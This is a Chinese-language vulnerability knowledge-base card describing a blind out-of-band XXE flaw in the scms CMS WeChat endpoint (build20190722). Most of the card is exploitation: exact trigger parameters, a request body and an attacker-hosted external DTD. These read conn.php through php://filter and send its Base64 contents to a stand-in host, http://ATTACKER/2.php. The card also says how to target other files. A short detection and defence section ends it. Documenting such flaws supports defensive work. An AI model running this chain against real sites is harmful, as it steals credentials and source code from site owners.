---
id: web-generic-xxe-scms-weixin-simplexml-oob
title: scms build20190722 微信公众号接口 simplexml_load_string 解析 php://input：signature 非空且 echostr 为空时盲 XXE，外部 DTD 经 php://filter Base64 外带源码
type: scenario
domain: web
path: web/generic/xxe
technique: scms-weixin-simplexml-http-input-oob-xxe
tags:
- php
- scms
- xxe
- blind
- oob
- external-dtd
- simplexml
- cms
cve: []
severity: high
confidence: high
affected_versions: scms build20190722
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V894
  verified_at: '2026-11-17T07:07:55+08:00'
  notes: 已对照原文与截图核对：img14 file_get_contents('php://input')→simplexml_load_string；img15 signature/nonce/timestamp/echostr 逻辑，仅 $signature!=''&&$echostr=='' 才解析；img19 外部 DTD 用 php://filter/read=convert.base64-encode/resource=../conn/conn.php + remote 1.xml + %send；img16/17/18 XXE 平台与写文件；img20 Base64 回传；与卡内两阶段 DTD PoC 一致（img23 首次请求返回 simplexml 解析告警属过程截图）。affected_versions 按原文 build20190722 设置。判重：与 PHP libxml NOENT 回显卡、原生 simplexml 卡信道不同（本卡盲 OOB 外部 DTD），dup-scan 无本卡 pair。未复现。
url: /docs/web/generic/xxe/web-generic-xxe-scms-weixin-simplexml-oob/
draft: false
kb_aliases:
- scms XXE
- scms 微信接口 XXE
- simplexml_load_string php://input
- signature echostr XXE
- 外部 DTD 参数实体外带
- php://filter convert.base64-encode XXE
---

## 一句话结论

scms（build20190722）的 `/weixin/index.php` 把 `php://input` 的 POST 原文交给 `simplexml_load_string()` 解析且未禁用外部实体，页面又没有输出点；当请求满足 `signature` 非空且 `echostr` 为空时，可提交带外部 DTD 的 XML，用 `php://filter/read=convert.base64-encode/resource=...` 读取任意文件，再通过参数实体拼进攻击者服务器的 URL 外带，Base64 解码即得源码/敏感文件。

## 原理

- **危险解析**：`/weixin/index.php` 中 `$postArr = file_get_contents("php://input"); $postObj = simplexml_load_string($postArr);`，POST body 完全可控；PHP 默认 libxml 实体加载未关闭时，XML 中的外部实体/外部 DTD 会被解析。
- **前置条件由代码控制**：脚本取 `signature`、`nonce`、`timestamp`、`echostr`；当 `echostr != ""` 时走验签、输出 echostr 后 `exit`，不会到达解析逻辑；只有 `signature != "" && echostr == ""` 时才执行 `php://input` + `simplexml_load_string`。
- **盲 XXE 外带链**：应用不回显实体内容，故使用两阶段外部 DTD：
  - 请求 XML 中声明 `%file`（用 `php://filter/read=convert.base64-encode/resource=../conn/conn.php` 读取源码，Base64 避免 `<?php` 破坏 XML）与 `%remote`（指向攻击者托管的 `1.xml`），并 `%remote; %send;` 触发。
  - 攻击者 `1.xml` 中定义 `%all` 参数实体，生成 `%send`：`<!ENTITY % all "<!ENTITY &#x25; send SYSTEM 'http://ATTACKER/2.php?id=%file;'>"> %all;`。
  - 解析器把 `%file`（Base64 文件内容）替换进 URL，向 `2.php` 发起 GET；攻击者从 HTTP 日志/落盘文件中取出 `id` 参数，Base64 解码得到文件内容（原文用 XXE 平台接收）。
- **为什么能读文件**：libxml 解析外部实体时以目标进程权限读取本地文件/URL，`php://filter` 可在读取阶段做 Base64 编码，整齐地带出二进制/源码内容；文件路径可用相对路径（原文即用相对路径读 `conn.php`）。

## 触发条件

- 目标为 scms build20190722（原文标注），`/weixin/index.php` 可从攻击者网络访问。
- 请求需带 `signature` 非空且 `echostr` 为空（例如 `?signature=123&echostr=`）。
- PHP/libxml 允许外部实体加载（旧版 PHP 默认允许；PHP 8 默认已禁用实体加载器）。
- 目标数据库/服务器能主动外连攻击者的 HTTP 服务（公网 IP 或可达内网）。
- 已知目标相对/绝对路径（如 `../conn/conn.php`）。

## 利用步骤

1. 探测：访问 `/weixin/index.php?signature=123&echostr=`，确认接口存在且不直接报错退出。
2. 在攻击者服务器放两个文件：`1.xml`（生成 `%send` 的外部 DTD）与 `2.php`（接收并记录 `id` 参数、写入文件）。
3. 构造请求 XML：
   - `<!DOCTYPE ANY [<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=../conn/conn.php"> <!ENTITY % remote SYSTEM "http://ATTACKER/1.xml"> %remote; %send;]>`
4. POST 该 XML 到 `/weixin/index.php?signature=123&echostr=`；解析时先加载远程 DTD，再把 Base64 文件内容拼进对 `2.php?id=...` 的请求。
5. 在 `2.php`/HTTP 日志中取出 `id` 值，Base64 解码得到文件内容（原文读取 `conn.php` 数据库配置等）。
6. 替换 `resource=` 路径可读取其他文件（源码、配置、密钥），结合源码进一步找 SQL 注入/后台等入口。

## PoC

请求体（原文形态）：

```xml
<?xml version="1.0"?>
<!DOCTYPE ANY[
  <!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=../conn/conn.php">
  <!ENTITY % remote SYSTEM "http://ATTACKER/1.xml">
  %remote;
  %send;
]>
```

攻击者 `1.xml`：

```xml
<!ENTITY % all "<!ENTITY &#x25; send SYSTEM 'http://ATTACKER/2.php?id=%file;'>">
%all;
```

`2.php` 把 `$_GET['id']` 写入文件或回显到平台；原文用 XXE 平台接收并在服务端还原文件内容。注意：真实站点利用需要目标能访问的公网服务器。

## 变体与关联

- 盲 XXE 通用外带（外部 DTD + 参数实体）在库内有基础卡；本卡是 scms 具体入口、前置条件（signature/echostr）与 `php://input` 传参形态。
- 若 XML 解析有回显，可直接用 `file:///` 或 `php://filter` 实体在响应中读文件（库内 PHP libxml NOENT 卡）。
- 若外部实体被禁用，可尝试 `expect://`、SSRF 或报错型 XXE。

## 检测与防御

- 检测：`/weixin/index.php` POST body 含 `<!DOCTYPE`、`<!ENTITY`、`SYSTEM`、`php://filter`、外部 URL；服务端对攻击者域名发起异常 HTTP 请求；`signature` 参数异常请求。
- 防御：解析用户 XML 前禁用外部实体（PHP 8 默认禁用；旧版用 `libxml_disable_entity_loader(true)` 或避免 `LIBXML_NOENT`）；对微信回调校验签名后再解析、限制 body 格式；出站防火墙限制服务器主动外连；将 `simplexml_load_string` 的解析结果与网络访问隔离。
